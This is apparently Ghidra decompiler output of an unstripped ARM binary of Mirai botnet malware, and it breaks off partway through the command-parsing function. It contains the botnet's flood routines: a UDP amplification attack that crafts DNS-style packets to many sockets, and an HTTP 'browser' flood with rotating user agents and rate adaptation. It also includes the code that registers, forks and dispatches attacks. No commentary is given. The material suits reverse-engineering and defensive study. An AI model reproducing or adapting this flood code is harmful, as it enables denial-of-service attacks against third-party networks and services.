/*
 * Decompilato con Ghidra 11.4.3
 * Programma: mirai_arm7_unstripped
 * Architettura: ARM:LE:32:v8
 * Filtro funzioni: .*
 */

// ---- frame_dummy @ 00008134 ----

void frame_dummy(void)

{
  if (DAT_00008180 != (code *)0x0) {
    (*DAT_00008180)(DAT_00008184,DAT_00008188);
  }
  if ((*DAT_0000818c != 0) && (DAT_00008190 != (code *)0x0)) {
    (*DAT_00008190)();
  }
  return;
}

// ---- attack_mixamp @ 000081d0 ----

void attack_mixamp(size_t param_1,sockaddr *param_2,undefined4 param_3,undefined4 param_4)

{
  undefined2 uVar1;
  void *pvVar2;
  uint uVar3;
  int iVar4;
  int __fd;
  uint uVar5;
  uint uVar6;
  sockaddr *__addr;
  int iVar7;
  int iVar8;
  size_t local_1fc;
  undefined1 auStack_1f8 [256];
  undefined1 local_f8;
  undefined1 local_f7;
  undefined1 local_f6;
  undefined1 local_f5;
  undefined1 local_f4;
  undefined1 local_f3;
  undefined1 local_f2;
  undefined1 local_f1;
  undefined1 local_f0;
  undefined1 local_ef;
  undefined1 local_ee;
  undefined1 local_ed;
  undefined1 local_ec;
  undefined1 local_eb;
  undefined1 local_ea;
  undefined1 local_e9;
  undefined1 local_e8;
  undefined1 local_e7;
  undefined1 local_e6;
  undefined1 local_e5;
  undefined1 local_e4;
  undefined1 local_e3;
  undefined1 local_e2;
  undefined1 local_e1;
  undefined1 local_e0;
  undefined4 local_78;
  undefined4 local_74;
  undefined4 local_70;
  undefined4 local_6c;
  undefined4 local_68;
  undefined4 local_64;
  undefined4 local_60;
  undefined4 local_5c;
  undefined4 local_58;
  undefined4 local_54;
  undefined4 local_50;
  undefined4 local_4c;
  undefined4 local_48;
  undefined4 uStack_44;
  undefined4 uStack_40;
  undefined4 uStack_3c;
  sockaddr local_38;
  
  pvVar2 = calloc(param_1,4);
  uVar3 = attack_get_opt_int(param_3,param_4,7,0xffff);
  iVar4 = attack_get_opt_int(param_3,param_4,0x21,0);
  local_38.sa_family = 2;
  local_38.sa_data[0] = '\0';
  local_38.sa_data[1] = '\0';
  local_38.sa_data[2] = '\0';
  local_38.sa_data[3] = '\0';
  local_38.sa_data[4] = '\0';
  local_38.sa_data[5] = '\0';
  local_38.sa_data[6] = '\0';
  local_38.sa_data[7] = '\0';
  local_38.sa_data[8] = '\0';
  local_38.sa_data[9] = '\0';
  local_38.sa_data[10] = '\0';
  local_38.sa_data[0xb] = '\0';
  local_38.sa_data[0xc] = '\0';
  local_38.sa_data[0xd] = '\0';
  local_74 = 0;
  local_70 = 0;
  local_6c = 0;
  local_68 = 0;
  local_64 = 0;
  local_60 = 0;
  local_5c = 0;
  local_58 = 0;
  local_54 = 0;
  local_50 = 0;
  local_4c = 0;
  local_78 = 0x2a030017;
  memcpy(auStack_1f8,DAT_00008540,0x5e);
  local_48 = *DAT_00008544;
  uStack_44 = DAT_00008544[1];
  uStack_40 = DAT_00008544[2];
  uStack_3c = DAT_00008544[3];
  if (param_1 != 0) {
    local_1fc = 0;
    iVar8 = 0;
    iVar7 = 0;
    __addr = param_2;
    do {
      __fd = socket(2,2,0x11);
      *(int *)(iVar8 + (int)pvVar2) = __fd;
      if (__fd != -1) {
        bind(__fd,&local_38,0x10);
        if ((uVar3 & 0xffff) == 0xffff) {
          switch(iVar4 % 4) {
          case 0:
            (param_2->sa_data + iVar7)[0] = '\0';
            (param_2->sa_data + iVar7)[1] = '5';
            break;
          case 1:
            (param_2->sa_data + iVar7)[0] = '\0';
            (param_2->sa_data + iVar7)[1] = '{';
            break;
          case 2:
            (param_2->sa_data + iVar7)[0] = '\a';
            (param_2->sa_data + iVar7)[1] = 'l';
            break;
          case 3:
            (param_2->sa_data + iVar7)[0] = '+';
            (param_2->sa_data + iVar7)[1] = -0x35;
          }
        }
        else {
          *(ushort *)(param_2->sa_data + iVar7) =
               (ushort)(byte)(uVar3 >> 8) | (ushort)((uVar3 & 0xff) << 8);
        }
        if ((byte)__addr[1].sa_data[2] < 0x20) {
          uVar6._0_2_ = __addr[1].sa_family;
          uVar6._2_1_ = __addr[1].sa_data[0];
          uVar6._3_1_ = __addr[1].sa_data[1];
          uVar5 = rand_next();
          uVar5 = (uVar6 >> 0x18 | (uVar6 & 0xff0000) >> 8 | (uVar6 & 0xff00) << 8 | uVar6 << 0x18)
                  + (uVar5 >> __addr[1].sa_data[2]);
          *(uint *)(__addr->sa_data + 2) =
               uVar5 >> 0x18 | (uVar5 & 0xff0000) >> 8 | (uVar5 & 0xff00) << 8 | uVar5 * 0x1000000;
        }
        connect(*(int *)(iVar8 + (int)pvVar2),__addr,0x10);
      }
      local_1fc = local_1fc + 1;
      iVar8 = iVar8 + 4;
      __addr = (sockaddr *)(__addr[1].sa_data + 6);
      iVar7 = iVar7 + 0x18;
    } while (local_1fc != param_1);
  }
  iVar4 = 0;
  do {
    for (; iVar4 < (int)param_1; iVar4 = iVar4 + 1) {
      uVar1 = rand_next();
      local_f8 = (undefined1)((ushort)uVar1 >> 8);
      local_eb = 0x69;
      local_ea = 0x73;
      local_e9 = 99;
      local_e7 = 0x6f;
      local_e6 = 0x72;
      local_e5 = 0x67;
      local_e2 = 0xff;
      local_f7 = (undefined1)uVar1;
      local_e8 = 3;
      local_e1 = 0;
      local_e0 = 1;
      local_f6 = 1;
      local_f5 = 0;
      local_f4 = 0;
      local_f3 = 1;
      local_f2 = 0;
      local_f1 = 0;
      local_f0 = 0;
      local_ef = 0;
      local_ee = 0;
      local_ed = 0;
      local_ec = 3;
      local_e4 = 0;
      local_e3 = 0;
      send(*(int *)((int)pvVar2 + iVar4 * 4),&local_f8,0x19,0x4000);
      send(*(int *)((int)pvVar2 + iVar4 * 4),&local_78,0x30,0x4000);
      send(*(int *)((int)pvVar2 + iVar4 * 4),auStack_1f8,0x5e,0x4000);
      send(*(int *)((int)pvVar2 + iVar4 * 4),&local_48,0x10,0x4000);
    }
    iVar4 = 0;
  } while( true );
}

// ---- attack_browser @ 000085b0 ----

void attack_browser(undefined4 param_1,int param_2,undefined4 param_3,undefined4 param_4)

{
  char *pcVar1;
  byte bVar2;
  ulonglong uVar3;
  ulonglong uVar4;
  longlong lVar5;
  bool bVar6;
  bool bVar7;
  int *piVar8;
  ushort uVar9;
  undefined2 uVar10;
  int iVar11;
  char *pcVar12;
  uint uVar13;
  char *pcVar14;
  int iVar15;
  time_t tVar16;
  FILE *__stream;
  void *pvVar17;
  char *pcVar18;
  size_t sVar19;
  int *piVar20;
  undefined4 uVar21;
  uint uVar22;
  uint uVar23;
  undefined4 uVar24;
  undefined4 uVar25;
  size_t sVar26;
  uint uVar27;
  uint uVar28;
  ssize_t sVar29;
  int *piVar30;
  int iVar31;
  int extraout_r1;
  int extraout_r1_00;
  int extraout_r1_01;
  undefined4 uVar32;
  int extraout_r1_02;
  undefined4 uVar33;
  bool bVar34;
  int iVar35;
  undefined4 uVar36;
  undefined4 *puVar37;
  int iVar38;
  int *local_1b58;
  size_t local_1b40;
  int local_1b30;
  int local_1b2c;
  int local_1b28;
  uint local_1b24;
  int local_1b1c;
  uint local_1b18;
  uint local_1b14;
  int local_1b10;
  undefined1 auStack_1af4 [4096];
  char acStack_af4 [2047];
  char acStack_2f5 [513];
  char acStack_f4 [127];
  undefined1 local_75;
  char local_74 [32];
  sockaddr local_54;
  pollfd local_44;
  timespec local_3c;
  socklen_t local_34;
  uint local_30;
  undefined4 local_2c [2];
  
  uVar9 = attack_get_opt_int(param_3,param_4,7,0x50);
  iVar11 = attack_get_opt_str(param_3,param_4,0x16,0);
  pcVar12 = (char *)attack_get_opt_str(param_3,param_4,8,0);
  local_1b40 = attack_get_opt_int(param_3,param_4,0x18,0x10);
  uVar13 = attack_get_opt_int(param_3,param_4,0x28,5000);
  pcVar14 = (char *)attack_get_opt_str(param_3,param_4,0x29,0);
  iVar15 = attack_get_opt_int(param_3,param_4,0x2a,0x3c);
  if ((int)local_1b40 < 1) {
    local_1b40 = 1;
  }
  else if (0x3f < (int)local_1b40) {
    local_1b40 = 0x40;
  }
  if ((int)uVar13 < 100) {
    uVar13 = 100;
  }
  if (iVar15 < 5) {
    iVar15 = 0x3c;
  }
  tVar16 = time((time_t *)0x0);
  if ((pcVar14 == (char *)0x0) || (__stream = fopen(pcVar14,DAT_000093ec), __stream == (FILE *)0x0))
  {
LAB_00008880:
    local_1b30 = 0;
  }
  else {
    pvVar17 = malloc(0x100);
    piVar20 = DAT_000093f0;
    *DAT_000093f0 = (int)pvVar17;
    piVar30 = DAT_000093f4;
    if (pvVar17 == (void *)0x0) {
      fclose(__stream);
      goto LAB_00008880;
    }
    *DAT_000093f4 = 0;
    pcVar14 = acStack_2f5 + 1;
    iVar31 = 0x40;
LAB_0000871c:
    pcVar18 = fgets(pcVar14,0x200,__stream);
    if (pcVar18 != (char *)0x0) {
      do {
        sVar19 = strlen(pcVar14);
        piVar8 = DAT_000093f4;
        if ((int)sVar19 < 1) {
          if (sVar19 == 0) goto LAB_0000871c;
        }
        else if (acStack_2f5[sVar19] == '\r' || acStack_2f5[sVar19] == '\n') {
          pcVar18 = pcVar14 + sVar19;
          do {
            sVar19 = sVar19 - 1;
            pcVar18[-1] = '\0';
            if (sVar19 == 0) goto LAB_0000871c;
            pcVar1 = pcVar18 + -2;
            pcVar18 = pcVar18 + -1;
          } while (*pcVar1 == '\r' || *pcVar1 == '\n');
        }
        iVar35 = iVar31;
        if (iVar31 <= *piVar30) {
          iVar35 = iVar31 << 1;
          pvVar17 = realloc((void *)*piVar20,iVar31 << 3);
          if (pvVar17 == (void *)0x0) break;
          *DAT_000093f0 = (int)pvVar17;
        }
        pvVar17 = malloc(sVar19 + 1);
        iVar31 = iVar35;
        if (pvVar17 == (void *)0x0) goto LAB_0000871c;
        memcpy(pvVar17,pcVar14,sVar19 + 1);
        iVar35 = *piVar8;
        *(void **)(*piVar20 + iVar35 * 4) = pvVar17;
        *piVar8 = iVar35 + 1;
        pcVar18 = fgets(pcVar14,0x200,__stream);
        if (pcVar18 == (char *)0x0) break;
      } while( true );
    }
    fclose(__stream);
    local_1b30 = *piVar30;
    if (0 < local_1b30) {
      local_1b2c = *piVar20;
      piVar20 = (int *)calloc(local_1b40,0x1c);
      if (piVar20 != (int *)0x0) {
        iVar31 = 0;
        local_1b58 = piVar20;
        local_1b28 = local_1b30;
        goto LAB_000088b8;
      }
      goto LAB_0000885c;
    }
  }
  local_1b2c = DAT_000093f8;
  local_1b28 = 8;
  piVar20 = (int *)calloc(local_1b40,0x1c);
  if (piVar20 != (int *)0x0) {
    iVar31 = 0;
    local_1b58 = piVar20;
LAB_000088b8:
    do {
      iVar31 = iVar31 + 1;
      *piVar20 = -1;
      piVar20[5] = 0;
      piVar20[6] = 0;
      piVar20 = piVar20 + 7;
    } while (iVar31 < (int)local_1b40);
    if (pcVar12 == (char *)0x0) {
      local_2c[0] = *(undefined4 *)(param_2 + 4);
      inet_ntop(2,local_2c,acStack_f4,0x80);
    }
    else {
      strncpy(acStack_f4,pcVar12,0x7f);
      local_75 = 0;
    }
    uVar21 = rand_next();
    __aeabi_uidivmod(uVar21,local_1b28);
    uVar22 = rand_next();
    uVar23 = DAT_000093fc;
    local_1b18 = uVar22 + (uint)((ulonglong)uVar22 * (ulonglong)DAT_000093fc >> 0x21) * -3;
    local_1b14 = rand_next(local_1b18,(int)((ulonglong)uVar22 * (ulonglong)DAT_000093fc));
    local_1b14 = local_1b14 + (uint)((ulonglong)local_1b14 * (ulonglong)uVar23 >> 0x21) * -3;
    local_1b24 = 0;
    bVar7 = false;
    local_1b1c = extraout_r1;
LAB_00008960:
    local_1b10 = time((time_t *)0x0);
    if (local_1b10 - tVar16 <= iVar15) {
      do {
        if (0 < (int)local_1b40) {
          uVar3 = (ulonglong)DAT_000093fc;
          uVar4 = (ulonglong)DAT_000093fc;
          sVar19 = 0;
          piVar20 = local_1b58;
LAB_00008a88:
          do {
            iVar31 = *piVar20;
            if (iVar31 < 0) {
              iVar31 = socket(2,1,6);
              *piVar20 = iVar31;
              if (-1 < iVar31) {
                if (iVar31 < 3) goto LAB_00008bb4;
                local_30 = 1;
                setsockopt(iVar31,6,1,&local_30,4);
                iVar31 = *piVar20;
                uVar23 = fcntl(iVar31,3,0);
                fcntl(iVar31,4,uVar23 | 0x800);
                __aeabi_idivmod(sVar19,param_1);
                puVar37 = (undefined4 *)(extraout_r1_02 * 0x18 + param_2);
                local_54._0_4_ = *puVar37;
                local_54.sa_data._2_4_ = puVar37[1];
                local_54.sa_data._6_4_ = puVar37[2];
                local_54.sa_data._10_4_ = puVar37[3];
                if (uVar9 == 0xffff) {
                  uVar10 = rand_next();
                  local_54.sa_data._0_2_ = uVar10;
                }
                else {
                  local_54.sa_data._0_2_ = uVar9 >> 8 | uVar9 << 8;
                }
                if (*(byte *)(puVar37 + 5) - 1 < 0x1f) {
                  uVar22 = puVar37[4];
                  uVar23 = rand_next();
                  uVar23 = (uVar22 >> 0x18 | (uVar22 & 0xff0000) >> 8 | (uVar22 & 0xff00) << 8 |
                           uVar22 << 0x18) + (uVar23 >> *(sbyte *)(puVar37 + 5));
                  local_54.sa_data._2_4_ =
                       uVar23 >> 0x18 | (uVar23 & 0xff0000) >> 8 | (uVar23 & 0xff00) << 8 |
                       uVar23 * 0x1000000;
                }
                connect(*piVar20,&local_54,0x10);
                *(undefined1 *)(piVar20 + 1) = 0;
                piVar20[6] = 0;
                piVar20[2] = local_1b10;
                piVar20[3] = 0;
                piVar20[4] = 0;
                piVar20[5] = 0;
              }
            }
            else {
              bVar2 = *(byte *)(piVar20 + 1);
              if (bVar2 == 0) {
                if (local_1b10 - piVar20[2] < 6) {
                  local_44.events = 4;
                  local_44.revents = (short)bVar2;
                  local_44.fd = iVar31;
                  iVar31 = poll(&local_44,1,0);
                  if (0 < iVar31) {
                    local_34 = 4;
                    local_30 = (uint)bVar2;
                    getsockopt(*piVar20,1,4,&local_30,&local_34);
                    if (local_30 != 0) {
LAB_00008bb0:
                      iVar31 = *piVar20;
                      goto LAB_00008bb4;
                    }
                    *(undefined1 *)(piVar20 + 1) = 1;
                  }
                }
                else {
LAB_00008bb4:
                  close(iVar31);
                  *piVar20 = -1;
                }
              }
              else {
                if (uVar13 <= (uint)piVar20[3]) {
                  close(iVar31);
                  sVar19 = sVar19 + 1;
                  *piVar20 = -1;
                  piVar20 = piVar20 + 7;
                  if (sVar19 == local_1b40) break;
                  goto LAB_00008a88;
                }
                clock_gettime(1,&local_3c);
                if (local_3c.tv_sec == piVar20[5]) {
                  bVar34 = local_3c.tv_nsec < piVar20[6];
                }
                else if (local_3c.tv_sec < piVar20[5]) {
                  bVar34 = true;
                }
                else {
                  bVar34 = false;
                }
                if (!bVar34) {
                  iVar31 = iVar11;
                  if (iVar11 == 0) {
                    uVar23 = rand_next();
                    iVar31 = *(int *)(DAT_00009438 + (uVar23 & 0xf) * 4);
                  }
                  __aeabi_uidivmod(local_1b1c,local_1b28);
                  uVar32 = *(undefined4 *)(local_1b2c + extraout_r1_01 * 4);
                  uVar36 = *(undefined4 *)
                            (DAT_00009400 +
                            (local_1b18 + (uint)(local_1b18 * uVar4 >> 0x21) * -3) * 4);
                  uVar33 = *(undefined4 *)
                            (DAT_00009404 +
                            (local_1b14 + (uint)(local_1b14 * uVar3 >> 0x21) * -3) * 4);
                  uVar23 = rand_next();
                  uVar21 = *(undefined4 *)(DAT_00009408 + (uVar23 & 3) * 4);
                  uVar23 = rand_next();
                  uVar24 = *(undefined4 *)(DAT_0000940c + (uVar23 & 3) * 4);
                  uVar23 = rand_next();
                  iVar35 = (int)((ulonglong)uVar23 * (ulonglong)DAT_00009410 >> 0x20);
                  pcVar12 = *(char **)(DAT_00009414 +
                                      (uVar23 + (iVar35 + (uVar23 - iVar35 >> 1) >> 2) * -7) * 4);
                  uVar25 = rand_next();
                  local_74[0] = '\0';
                  uVar23 = rand_next();
                  if ((uVar23 & 3) == 0) {
                    uVar23 = rand_next();
                    uVar22 = rand_next();
                    uVar27 = rand_next();
                    uVar28 = rand_next();
                    snprintf(local_74,0x20,DAT_0000942c,uVar23 & 0xff,uVar22 & 0xff,uVar27 & 0xff,
                             uVar28 & 0xff);
                  }
                  if (*pcVar12 == '\0') {
                    pcVar12 = DAT_00009430;
                    if (local_74[0] != '\0') {
                      pcVar12 = DAT_00009428;
                    }
                    sVar26 = snprintf(acStack_af4,0x800,pcVar12,iVar31,uVar25,acStack_f4,uVar36,
                                      uVar33,uVar32,uVar21,uVar24);
                  }
                  else if (local_74[0] == '\0') {
                    sVar26 = snprintf(acStack_af4,0x800,DAT_00009434,iVar31,uVar25,acStack_f4,uVar36
                                      ,uVar33,uVar32,uVar21,pcVar12,uVar24);
                  }
                  else {
                    sVar26 = snprintf(acStack_af4,0x800,DAT_00009418,iVar31,uVar25,acStack_f4,uVar36
                                      ,uVar33,uVar32,uVar21,pcVar12,uVar24,local_74);
                  }
                  if (sVar26 - 1 < 0x7ff) {
                    iVar31 = send(*piVar20,acStack_af4,sVar26,0x4040);
                    if (iVar31 < 0) {
                      piVar30 = __GI___errno_location();
                      if (*piVar30 != 0xb) goto LAB_00008bb0;
                    }
                    else {
                      while (iVar31 < (int)sVar26) {
                        sVar29 = send(*piVar20,acStack_af4 + iVar31,sVar26 - iVar31,0x4040);
                        if (sVar29 < 1) {
                          if (sVar29 == 0) goto LAB_00008bb0;
                          piVar30 = __GI___errno_location();
                          if (*piVar30 != 0xb) goto LAB_00008bb0;
                          local_44.fd = *piVar20;
                          local_44.events = 4;
                          local_44.revents = 0;
                          poll(&local_44,1,10);
                        }
                        else {
                          iVar31 = iVar31 + sVar29;
                        }
                      }
                      piVar20[3] = piVar20[3] + 1;
                      if (bVar7) {
                        uVar23 = rand_next();
                        iVar31 = uVar23 + (uint)((ulonglong)uVar23 * (ulonglong)DAT_0000941c >> 0x30
                                                ) * -80000 + 20000;
                      }
                      else {
                        uVar23 = rand_next();
                        iVar31 = uVar23 + (uint)((ulonglong)uVar23 * (ulonglong)DAT_00009420 >> 0x29
                                                ) * -8000;
                      }
                      clock_gettime(1,(timespec *)(piVar20 + 5));
                      iVar31 = iVar31 * 1000 + piVar20[6];
                      piVar20[6] = iVar31;
                      if (999999999 < iVar31) {
                        iVar35 = piVar20[5];
                        do {
                          iVar31 = iVar31 + -1000000000;
                          iVar35 = iVar35 + 1;
                          piVar20[5] = iVar35;
                          piVar20[6] = iVar31;
                        } while (999999999 < iVar31);
                      }
                      if ((piVar20[3] & 3U) == 0) {
                        iVar35 = *piVar20;
                        sVar26 = recv(iVar35,auStack_1af4,0x1000,0x40);
                        bVar34 = true;
                        iVar31 = 0;
                        while (0 < (int)sVar26) {
                          if (bVar34) {
                            if (((((int)sVar26 < 0xc) ||
                                 (iVar31 = memcmp(auStack_1af4,DAT_00009424,5), iVar31 != 0)) ||
                                (pvVar17 = memchr(auStack_1af4,0x20,sVar26), pvVar17 == (void *)0x0)
                                ) || ((int)sVar26 < (4 - (int)auStack_1af4) + (int)pvVar17)) {
LAB_00008e7c:
                              iVar31 = 0;
                            }
                            else {
                              iVar38 = 1;
                              iVar31 = 0;
                              do {
                                uVar23 = *(byte *)(iVar38 + (int)pvVar17) - 0x30;
                                iVar38 = iVar38 + 1;
                                if (9 < (uVar23 & 0xff)) goto LAB_00008e7c;
                                iVar31 = uVar23 + iVar31 * 10;
                              } while (iVar38 != 4);
                            }
                          }
                          bVar34 = false;
                          sVar26 = recv(iVar35,auStack_1af4,0x1000,0x40);
                        }
                        if ((sVar26 == 0) || (piVar30 = __GI___errno_location(), *piVar30 != 0xb)) {
                          bVar34 = true;
                        }
                        else {
                          bVar34 = false;
                        }
                        bVar6 = iVar31 == 0x1ad || iVar31 == 0x193;
                        if (bVar6) {
                          piVar20[4] = piVar20[4] + 1;
                        }
                        if (bVar34) {
                          close(*piVar20);
                          *piVar20 = -1;
                        }
                        lVar5 = (ulonglong)(local_1b24 * 0x3e3) * (ulonglong)DAT_00009420;
                        if (bVar6) {
                          iVar31 = 5;
                        }
                        else {
                          iVar31 = 0;
                        }
                      }
                      else {
                        lVar5 = CONCAT44((int)((ulonglong)(local_1b24 * 0x3e3) *
                                               (ulonglong)DAT_00009420 >> 0x20),local_1b24);
                        iVar31 = 0;
                      }
                      local_1b24 = (uint)((ulonglong)lVar5 >> 0x26) + iVar31;
                    }
                  }
                }
              }
            }
            sVar19 = sVar19 + 1;
            piVar20 = piVar20 + 7;
          } while (sVar19 != local_1b40);
        }
        bVar34 = (bool)(bVar7 ^ 1);
        if (local_1b24 < 0x12d) {
          bVar34 = false;
        }
        if (!bVar34) goto LAB_0000913c;
        __aeabi_uidivmod(local_1b1c + 1,local_1b28);
        local_1b18 = local_1b18 + 1 +
                     (uint)((ulonglong)(local_1b18 + 1) * (ulonglong)DAT_000093fc >> 0x21) * -3;
        local_1b14 = local_1b14 + 1 +
                     (uint)((ulonglong)(local_1b14 + 1) * (ulonglong)DAT_000093fc >> 0x21) * -3;
        bVar7 = true;
        local_1b10 = time((time_t *)0x0);
        local_1b1c = extraout_r1_00;
        if (iVar15 < local_1b10 - tVar16) break;
      } while( true );
    }
    free(local_1b58);
    if (local_1b30 == 0) {
      return;
    }
    goto LAB_00008b98;
  }
LAB_0000885c:
  if (local_1b30 != 0) {
LAB_00008b98:
    free_ua_file();
  }
  return;
LAB_0000913c:
  if (local_1b24 < 0x32) {
    bVar7 = false;
  }
  goto LAB_00008960;
}

// ---- attack_get_opt_str @ 0000943c ----

undefined4 attack_get_opt_str(int param_1,undefined4 *param_2,uint param_3,undefined4 param_4)

{
  undefined4 *puVar1;
  int iVar2;
  
  if (param_1 != 0) {
    if (*(byte *)(param_2 + 1) != param_3) {
      iVar2 = 0;
      puVar1 = param_2 + 2;
      do {
        param_2 = puVar1;
        iVar2 = iVar2 + 1;
        if (param_1 == iVar2) {
          return param_4;
        }
        puVar1 = param_2 + 2;
      } while (*(byte *)(param_2 + 1) != param_3);
    }
    param_4 = *param_2;
  }
  return param_4;
}

// ---- add_attack @ 000094dc ----

void add_attack(undefined1 param_1,undefined4 param_2)

{
  byte bVar1;
  byte *pbVar2;
  undefined4 *puVar3;
  undefined4 *__ptr;
  void *pvVar4;
  
  __ptr = (undefined4 *)calloc(1,8);
  if (__ptr != (undefined4 *)0x0) {
    *(undefined1 *)(__ptr + 1) = param_1;
    puVar3 = DAT_00009564;
    pbVar2 = DAT_00009560;
    bVar1 = *DAT_00009560;
    *__ptr = param_2;
    pvVar4 = realloc((void *)*puVar3,(bVar1 + 1) * 4);
    *puVar3 = pvVar4;
    if (pvVar4 == (void *)0x0) {
      free(__ptr);
      *pbVar2 = 0;
    }
    else {
      bVar1 = *pbVar2;
      *(undefined4 **)((int)pvVar4 + (uint)bVar1 * 4) = __ptr;
      *pbVar2 = bVar1 + 1;
    }
  }
  return;
}

// ---- attack_init @ 00009568 ----

undefined4 attack_init(void)

{
  byte *pbVar1;
  int *piVar2;
  undefined4 uVar3;
  void *pvVar4;
  int iVar5;
  
  piVar2 = DAT_0000967c;
  pbVar1 = DAT_00009678;
  if (*DAT_00009678 != 0) {
    iVar5 = 0;
    do {
      pvVar4 = *(void **)(*piVar2 + iVar5 * 4);
      iVar5 = iVar5 + 1;
      if (pvVar4 != (void *)0x0) {
        free(pvVar4);
      }
    } while (iVar5 < (int)(uint)*pbVar1);
  }
  pvVar4 = (void *)*piVar2;
  if (pvVar4 != (void *)0x0) {
    free(pvVar4);
  }
  *DAT_0000967c = 0;
  uVar3 = DAT_00009680;
  *pbVar1 = 0;
  add_attack(0,uVar3);
  add_attack(1,DAT_00009684);
  add_attack(2,DAT_00009688);
  add_attack(3,DAT_0000968c);
  add_attack(4,DAT_00009690);
  add_attack(6,DAT_00009694);
  add_attack(5,DAT_00009698);
  add_attack(7,DAT_0000969c);
  add_attack(8,DAT_000096a0);
  add_attack(9,DAT_000096a4);
  add_attack(10,DAT_000096a8);
  add_attack(0x60,DAT_000096ac);
  add_attack(0xf,DAT_000096b0);
  add_attack(0xb,DAT_000096b4);
  return 1;
}

// ---- attack_get_opt_ip @ 000096b8 ----

in_addr_t attack_get_opt_ip(void)

{
  char *__cp;
  in_addr_t in_r3;
  
  __cp = (char *)attack_get_opt_str();
  if (__cp != (char *)0x0) {
    in_r3 = inet_addr(__cp);
  }
  return in_r3;
}

// ---- attack_get_opt_int @ 000096e4 ----

undefined4 attack_get_opt_int(void)

{
  int iVar1;
  undefined4 in_r3;
  
  iVar1 = attack_get_opt_str();
  if (iVar1 != 0) {
    in_r3 = util_atoi(iVar1,10);
  }
  return in_r3;
}

// ---- attack_start @ 00009714 ----

void attack_start(uint param_1,uint param_2,undefined4 param_3,undefined4 param_4,undefined1 param_5
                 ,undefined4 param_6)

{
  byte *pbVar1;
  int *piVar2;
  __pid_t _Var3;
  int iVar4;
  uint uVar5;
  undefined4 *puVar6;
  
  piVar2 = DAT_00009838;
  pbVar1 = DAT_00009834;
  if (((*DAT_00009834 != 0) && (*DAT_00009838 != 0)) && (_Var3 = fork(), _Var3 != -1)) {
    if (_Var3 < 1) {
      _Var3 = fork();
      if (_Var3 != -1) {
        if (_Var3 == 0) {
          if (0 < (int)param_1) {
            sleep(param_1);
          }
          _Var3 = getppid();
          kill(_Var3,9);
          _exit(0);
        }
        if (*pbVar1 != 0) {
          uVar5 = 0;
          do {
            puVar6 = *(undefined4 **)(*piVar2 + uVar5 * 4);
            if ((puVar6 != (undefined4 *)0x0) && (*(byte *)(puVar6 + 1) == param_2)) {
              (*(code *)*puVar6)(param_3,param_4,param_5,param_6);
              break;
            }
            uVar5 = uVar5 + 1;
          } while (uVar5 != *pbVar1);
        }
      }
      _exit(0);
    }
    iVar4 = 0;
    do {
      if (*(int *)(DAT_0000983c + iVar4 * 4) == 0) {
        *(__pid_t *)(DAT_0000983c + iVar4 * 4) = _Var3;
        return;
      }
      iVar4 = iVar4 + 1;
    } while (iVar4 != 8);
  }
  return;
}

// ---- attack_kill_all @ 00009840 ----

void attack_kill_all(void)

{
  int iVar1;
  int iVar2;
  
  iVar1 = DAT_000098a4;
  iVar2 = 0;
  do {
    while (*(__pid_t *)(iVar2 + iVar1) != 0) {
      kill(*(__pid_t *)(iVar2 + iVar1),9);
      *(undefined4 *)(iVar2 + DAT_000098a4) = 0;
      iVar2 = iVar2 + 4;
      if (iVar2 == 0x20) {
        return;
      }
    }
    *(undefined4 *)(iVar2 + DAT_000098a4) = 0;
    iVar2 = iVar2 + 4;
  } while (iVar2 != 0x20);
  return;
}

// ---- attack_parse @ 000098a8 ----

void attack_parse(uint *param_1,int param_2)

{
  int iVar1;
  uint uVar2;
  undefined2 *__ptr;
  byte *pbVar3;
  void *pvVar4;
  int *piVar5;
  uint uVar6;
  undefined4 uVar7;
  uint uVar8;
  int iVar9;
  byte *pbVar10;
  undefined4 *puVar11;
  int iVar12;
  uint __nmemb;
  undefined4 *__ptr_00;
  uint *puVar13;
  undefined2 *puVar14;
  
  if (3 < param_2) {
    uVar6 = *param_1;
    uVar6 = uVar6 >> 0x18 | (uVar6 & 0xff0000) >> 8 | (uVar6 & 0xff00) << 8 | uVar6 << 0x18;
    if ((((param_2 != 4) && (uVar2 = param_1[1], param_2 != 5)) &&
        (__nmemb = (uint)*(byte *)((int)param_1 + 5), __nmemb != 0)) &&
       ((iVar9 = param_2 + -6, (int)(iVar9 + __nmemb * -5) < 0 == SBORROW4(iVar9,__nmemb * 5) &&
        (__ptr = (undefined2 *)calloc(__nmemb,0x18), __ptr != (undefined2 *)0x0)))) {
      pbVar10 = (byte *)((int)param_1 + 0xb);
      puVar14 = __ptr;
      do {
        iVar12 = iVar9;
        pbVar3 = pbVar10;
        uVar7 = *(undefined4 *)(pbVar3 + -5);
        *(undefined4 *)(puVar14 + 8) = uVar7;
        iVar9 = iVar12 + -5;
        *(byte *)(puVar14 + 10) = pbVar3[-1];
        *puVar14 = 2;
        *(undefined4 *)(puVar14 + 2) = uVar7;
        puVar14[1] = 0;
        puVar14 = puVar14 + 0xc;
        pbVar10 = pbVar3 + 5;
      } while (iVar9 != param_2 + __nmemb * -5 + -6);
      if (iVar9 < 1) {
        __ptr_00 = (undefined4 *)0x0;
      }
      else {
        param_1 = (uint *)(uint)*pbVar3;
        if (param_1 == (uint *)0x0) {
          __ptr_00 = (undefined4 *)0x0;
LAB_00009a94:
          __ptr_00 = (undefined4 *)realloc(__ptr_00,((int)param_1 + 1) * 8);
          if (__ptr_00 != (undefined4 *)0x0) {
            *(undefined1 *)(__ptr_00 + (int)param_1 * 2 + 1) = 0x2a;
            pvVar4 = calloc(0x10,1);
            __ptr_00[(int)param_1 * 2] = pvVar4;
            if (pvVar4 != (void *)0x0) {
              util_itoa(uVar6,10,pvVar4);
              param_1 = (uint *)((int)param_1 + 1U & 0xff);
              piVar5 = __GI___errno_location();
              *piVar5 = 0;
              attack_start(uVar6,(char)uVar2,__nmemb,__ptr,param_1,__ptr_00);
            }
          }
        }
        else {
          __ptr_00 = (undefined4 *)calloc((size_t)param_1,8);
          if (((__ptr_00 != (undefined4 *)0x0) && (iVar12 != 6)) &&
             (*(byte *)(__ptr_00 + 1) = pbVar3[1], iVar12 != 7)) {
            uVar8 = (uint)pbVar3[2];
            iVar12 = iVar12 + -8;
            if ((int)uVar8 <= iVar12) {
              puVar13 = (uint *)0x0;
              pbVar10 = pbVar3 + 3;
              puVar11 = __ptr_00;
              while( true ) {
                pvVar4 = calloc(uVar8 + 1,1);
                puVar13 = (uint *)((int)puVar13 + 1);
                *puVar11 = pvVar4;
                if (pvVar4 == (void *)0x0) break;
                util_memcpy(pvVar4,pbVar10,uVar8);
                iVar9 = iVar12 - uVar8;
                puVar11 = __ptr_00 + (int)puVar13 * 2;
